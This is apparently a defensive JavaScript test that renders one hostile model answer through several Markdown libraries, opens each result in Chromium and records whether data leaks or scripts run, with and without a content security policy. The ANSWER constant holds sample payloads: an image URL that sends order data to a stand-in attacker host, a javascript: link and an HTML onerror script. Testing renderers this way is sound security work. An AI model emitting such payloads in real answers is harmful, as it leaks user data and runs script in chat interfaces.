/**
 * Renders one hostile model answer with popular Markdown libraries on default
 * settings, opens the result in Chromium and records what really happened:
 * did the browser send data out, and did a script run.
 */
import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { marked } from 'marked';
import MarkdownIt from 'markdown-it';
import showdown from 'showdown';
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown';
import rehypeRaw from 'rehype-raw';
import { Streamdown } from 'streamdown';
import createDOMPurify from 'dompurify';
import { JSDOM } from 'jsdom';
import { chromium } from 'playwright';

const ANSWER = `Your order is on its way.

![status](https://evil.example/pixel.png?d=order-1042-anna)

[Track the parcel](javascript:void(window.__ran='link'))

<img src="/missing.png" onerror="window.__ran='html'">
`;

const purify = createDOMPurify(new JSDOM('').window);
const react = (component, props = {}) =>
  renderToStaticMarkup(createElement(component, props, ANSWER));

const IMAGE_HOSTS = new Set(['cdn.shop.example']);
/** Keeps images from known hosts only. Links go through the library default. */
const urlTransform = (url, key) => {
  if (key !== 'src') return defaultUrlTransform(url);
  return URL.canParse(url) && IMAGE_HOSTS.has(new URL(url).hostname) ? url : undefined;
};

/** Library name to the HTML it produces with default settings, except the last one. */
const OUTPUTS = {
  marked: marked.parse(ANSWER),
  'marked + DOMPurify': purify.sanitize(marked.parse(ANSWER)),
  showdown: new showdown.Converter().makeHtml(ANSWER),
  'markdown-it': new MarkdownIt().render(ANSWER),
  'markdown-it html:true': new MarkdownIt({ html: true }).render(ANSWER),
  'react-markdown': react(ReactMarkdown),
  'react-markdown + rehype-raw': react(ReactMarkdown, { rehypePlugins: [rehypeRaw] }),
  streamdown: react(Streamdown),
  'react-markdown + host list': react(ReactMarkdown, { urlTransform }),
};

const CSP = "default-src 'self'; img-src 'self'; script-src 'self'";

/** Loads the HTML as a real page and reports requests, scripts and the link. */
async function observe(browser, html, csp) {
  const page = await browser.newPage();
  const leaked = [];
  await page.route('**/*', (route) => {
    const url = route.request().url();
    if (url.includes('evil.example')) {
      leaked.push(url);
      return route.abort();
    }
    if (url.endsWith('/chat')) {
      return route.fulfill({
        contentType: 'text/html',
        headers: csp ? { 'content-security-policy': csp } : {},
        body: `<!doctype html><body>${html}</body>`,
      });
    }
    return route.fulfill({ status: 404 });
  });
  await page.goto('https://app.example/chat');
  await page.waitForTimeout(300);
  const htmlRan = (await page.evaluate(() => window.__ran)) === 'html';
  const link = page.locator('a[href^="javascript:"]').first();
  let linkRan = false;
  if (await link.count()) {
    await link.click();
    await page.waitForTimeout(100);
    linkRan = (await page.evaluate(() => window.__ran)) === 'link';
  }
  await page.close();
  return { 'data sent out': leaked.length > 0, 'HTML script ran': htmlRan, 'link script ran': linkRan };
}

const browser = await chromium.launch();
for (const [title, csp] of [['no CSP', null], [CSP, CSP]]) {
  console.log(`\n${title}`);
  const rows = {};
  for (const [name, html] of Object.entries(OUTPUTS)) rows[name] = await observe(browser, html, csp);
  console.table(rows);
}
await browser.close();
